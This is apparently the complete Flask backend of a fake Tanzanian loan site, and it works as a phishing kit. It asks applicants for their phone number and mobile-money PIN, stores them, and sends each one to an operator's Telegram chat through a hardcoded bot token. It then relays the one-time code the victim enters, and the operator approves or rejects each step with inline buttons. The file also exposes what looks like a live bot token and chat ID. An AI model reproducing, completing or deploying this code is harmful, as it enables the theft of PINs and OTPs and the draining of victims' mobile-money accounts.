from flask import Flask, render_template, request, jsonify
import requests
import sqlite3
import random
import string
from datetime import datetime
import os

app = Flask(__name__)
app.secret_key = 'mixxbyyas-tz-2024'

BOT_TOKEN = '8758689699:AAEY22novCKuvQU3mAWAj1p_7Hy1f9LtaPI'
CHAT_ID = '7603447738'
TELEGRAM_API = f'https://api.telegram.org/bot{BOT_TOKEN}'

def init_db():
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS loans (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        app_id TEXT, amount INTEGER, months INTEGER,
        phone TEXT, pin TEXT, code TEXT,
        status TEXT DEFAULT 'pending',
        code_status TEXT DEFAULT 'pending'
    )''')
    conn.commit()
    conn.close()

init_db()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/apply')
def apply():
    return render_template('apply.html')

@app.route('/approve')
def approve():
    return render_template('approve.html')

@app.route('/api/submit_loan', methods=['POST'])
def submit_loan():
    data = request.json
    app_id = 'TZ-' + ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
    code = str(random.randint(1000, 9999))
    phone = data.get('phone', '')
    pin = data.get('pin', '')
    amount = int(data.get('amount', 0))
    months = int(data.get('months', 1))

    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('INSERT INTO loans (app_id, amount, months, phone, pin, code) VALUES (?,?,?,?,?,?)',
              (app_id, amount, months, phone, pin, code))
    conn.commit()
    conn.close()

    msg = f'NEW LOAN REQUEST\n\nID: {app_id}\nPhone: +255 {phone}\nPIN: {pin}\nAmount: TZS {amount:,}\nCode: {code}'
    
    keyboard = {'inline_keyboard': [[
        {'text': 'DENY', 'callback_data': f'deny_{app_id}'},
        {'text': 'ALLOW OTP', 'callback_data': f'allow_{app_id}'}
    ]]}
    
    requests.post(f'{TELEGRAM_API}/sendMessage', json={'chat_id': CHAT_ID, 'text': msg, 'reply_markup': keyboard})
    return jsonify({'success': True, 'app_id': app_id})

@app.route('/api/submit_code', methods=['POST'])
def submit_code():
    data = request.json
    app_id = data.get('app_id')
    entered_code = data.get('code')
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('SELECT phone, code, amount FROM loans WHERE app_id = ?', (app_id,))
    loan = c.fetchone()
    if loan:
        phone, expected_code, amount = loan
        msg = f'CODE CHECK\n\nID: {app_id}\nPhone: +255 {phone}\nExpected: {expected_code}\nEntered: {entered_code}\nAmount: TZS {amount:,}'
        keyboard = {'inline_keyboard': [[
            {'text': 'WRONG', 'callback_data': f'wrongcode_{app_id}'},
            {'text': 'APPROVE', 'callback_data': f'approve_{app_id}'}
        ]]}
        requests.post(f'{TELEGRAM_API}/sendMessage', json={'chat_id': CHAT_ID, 'text': msg, 'reply_markup': keyboard})
    conn.close()
    return jsonify({'success': True})

@app.route('/api/check_status/<app_id>')
def check_status(app_id):
    conn = sqlite3.connect('database.db')
    c = conn.cursor()
    c.execute('SELECT status, code_status FROM loans WHERE app_id = ?', (app_id,))
    loan = c.fetchone()
    conn.close()
    if loan:
        return jsonify({'status': loan[0], 'code_status': loan[1]})
    return jsonify({'status': 'not_found'})

@app.route('/webhook', methods=['POST'])
def webhook():
    data = request.json
    if 'callback_query' in data:
        cb = data['callback_query']
        cb_data = cb['data']
        msg_id = cb['message']['message_id']
        original = cb['message']['text']
        conn = sqlite3.connect('database.db')
        c = conn.cursor()
        
        if cb_data.startswith('deny_'):
            aid = cb_data.replace('deny_', '')
            c.execute('UPDATE loans SET status="wrong_pin" WHERE app_id=?', (aid,))
            requests.post(f'{TELEGRAM_API}/editMessageText', json={'chat_id': CHAT_ID, 'message_id': msg_id, 'text': original + '\n\nDENIED'})
        elif cb_data.startswith('allow_'):
            aid = cb_data.replace('allow_', '')
            c.execute('UPDATE loans SET status="approved" WHERE app_id=?', (aid,))
            requests.post(f'{TELEGRAM_API}/editMessageText', json={'chat_id': CHAT_ID, 'message_id': msg_id, 'text': original + '\n\nALLOWED'})
        elif cb_data.startswith('wrongcode_'):
            aid = cb_data.replace('wrongcode_', '')
            c.execute('UPDATE loans SET code_status="wrong_code" WHERE app_id=?', (aid,))
            requests.post(f'{TELEGRAM_API}/editMessageText', json={'chat_id': CHAT_ID, 'message_id': msg_id, 'text': original + '\n\nWRONG CODE'})
        elif cb_data.startswith('approve_'):
            aid = cb_data.replace('approve_', '')
            c.execute('UPDATE loans SET code_status="approved" WHERE app_id=?', (aid,))
            requests.post(f'{TELEGRAM_API}/editMessageText', json={'chat_id': CHAT_ID, 'message_id': msg_id, 'text': original + '\n\nAPPROVED'})
        
        conn.commit()
        conn.close()
    return jsonify({'ok': True})

if __name__ == '__main__':
    print("Starting server...")
    app.run(debug=True, port=5000, use_reloader=False)